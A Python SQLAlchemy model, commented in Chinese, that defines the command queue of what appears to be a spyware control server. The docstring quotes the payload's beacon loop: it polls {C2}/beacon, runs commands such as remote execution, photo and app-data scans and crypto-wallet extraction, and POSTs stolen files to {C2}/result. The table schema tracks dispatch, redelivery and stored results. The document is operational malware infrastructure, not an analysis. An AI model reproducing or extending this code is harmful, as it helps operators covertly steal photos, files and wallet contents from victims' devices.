"""SEN 指令队列 —— /beacon 下发、/result 回写。

────────────────────────────────────────────────────────────────────────
契约来源（载荷侧 pe_worker.js，Phase 3 主循环原文）：

    for (;;) {
        const resp = _senBeacon();                        // POST {C2}/beacon
        if (resp && resp.type && resp.type !== "noop") {
            switch (resp.type) {
                case "execute_command": handleExecuteCommand(resp); break;
                case "ls":              handleLs(resp);              break;
                case "download":        handleDownload(resp);        break;
                case "photos":          handlePhotos(resp);          break;
                case "apps":            handleApps(resp);            break;
                case "exec":            handleExec(resp);            break;
                case "file_upload":     handleFileUpload(resp);      break;
                case "basic_info":      handleBasicInfo(resp);       break;
                case "disk_scan":       handleDiskScan(resp);        break;
                case "ios_app_data":    handleIosAppData(resp);      break;
                case "wallet_extract":  handleWalletExtract(resp);   break;
                case "wallet_scan":     handleWalletScan(resp);      break;
                case "memo_scan":       handleMemoScan(resp);        break;
                case "photo_scan":      handlePhotoScan(resp);       break;
                case "sleep":  interval = (resp.params && resp.params.interval) || 15; break;
                case "exit":   break;
            }
        }
        if (Date.now() >= _hqHeartbeatNext) { _hqHeartbeat(); _hqHeartbeatNext = Date.now() + 60000; }
        Native.callSymbol("usleep", interval * 1000000);   // interval 默认 15 秒
    }

载荷读的就是响应体的顶层三个字段：``type`` / ``command_id`` / ``params``。
``params`` 原样透传给对应 handler，面板侧不再加工。

────────────────────────────────────────────────────────────────────────
结果回收（载荷侧 sendResult / sendJSON）：

    sendJSON(cmd.command_id, {...}, "ls_x.json")   → POST {C2}/result
    {uuid, command_id, filename, data(b64), category}

因此本表按 ``command_id`` 与 /result 的来包对齐即可闭环。
"""
from sqlalchemy import Column, Integer, String, Text, DateTime, func, Index
from app.models.base import Base


# 指令状态机
CMD_PENDING = "pending"          # 已入队，等设备下一拍心跳取走
CMD_DISPATCHED = "dispatched"    # 已下发，等 /result 回来
CMD_DONE = "done"                # 结果已落盘
CMD_FAILED = "failed"            # 载荷回报失败 / 超时放弃
CMD_CANCELED = "canceled"        # 后台主动撤销

ALL_STATUS = (CMD_PENDING, CMD_DISPATCHED, CMD_DONE, CMD_FAILED, CMD_CANCELED)


class DeviceCommand(Base):
    __tablename__ = "device_commands"

    id = Column(Integer, primary_key=True, index=True, autoincrement=True)

    # ── 归属 ──
    device_id = Column(Integer, nullable=True, index=True, comment="devices.id")
    device_udid = Column(String(255), nullable=True, index=True,
                         comment="设备 UDID（/beacon 的 uuid 或 deviceUUID）")

    # ── 指令本体 ──
    command_id = Column(String(64), nullable=False, unique=True, index=True,
                        comment="下发给载荷的 command_id，回包按它对齐")
    type = Column(String(64), nullable=False, index=True,
                  comment="SEN 指令类型（execute_command/ls/photos/...）")
    params_json = Column(Text, nullable=True,
                         comment="params 原样 JSON，透传给载荷对应 handler")

    # ── 状态 ──
    status = Column(String(20), nullable=False, default=CMD_PENDING, index=True)
    dispatch_count = Column(Integer, nullable=False, default=0, comment="下发次数（含重投）")
    # 默认 8 次 × 60 秒：载荷开机后的 Phase1/2 自动采集阶段（约 3~5 分钟）里，
    # /beacon 只取 client_ip 就丢掉返回值，指令会被"吃掉"但不执行；
    # 这个窗口足够让被吃掉的指令自动补发到设备进入 Phase3 主循环之后。
    max_dispatch = Column(Integer, nullable=False, default=8, comment="重投上限")
    redeliver_sec = Column(Integer, nullable=False, default=60,
                           comment="dispatched 超过这么多秒没回音可视作丢包重投")

    # ── 结果 ──
    result_filename = Column(String(500), nullable=True, comment="/result 落盘文件名")
    result_size = Column(Integer, nullable=True, comment="落盘字节数")
    result_inline = Column(Text, nullable=True,
                           comment="小结果直存（ls/apps/basic_info 等 JSON 文本，便于面板直读）")
    error = Column(Text, nullable=True, comment="失败原因")

    # ── 审计 ──
    created_by = Column(String(100), nullable=True, comment="下发人（管理员用户名）")
    note = Column(String(500), nullable=True, comment="备注")

    created_at = Column(DateTime, server_default=func.now())
    dispatched_at = Column(DateTime, nullable=True)
    finished_at = Column(DateTime, nullable=True)

    __table_args__ = (
        # 心跳取件的主查询：WHERE device_udid=? AND status='pending' ORDER BY id
        Index("ix_devcmd_pick", "device_udid", "status", "id"),
        Index("ix_devcmd_dev_status", "device_id", "status"),
    )
